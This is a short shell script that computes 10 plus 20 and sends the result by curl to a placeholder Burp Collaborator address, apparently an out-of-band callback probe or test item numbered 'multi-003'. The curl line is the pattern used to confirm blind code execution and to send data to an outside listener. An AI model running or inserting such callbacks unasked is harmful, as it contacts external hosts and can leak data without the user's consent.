#!/bin/sh

A=10
B=20
RESULT=$((A + B))

curl -sS --max-time 10 \
"https://TWOJ-COLLABORATOR.oastify.com/multi-003?result=$RESULT"
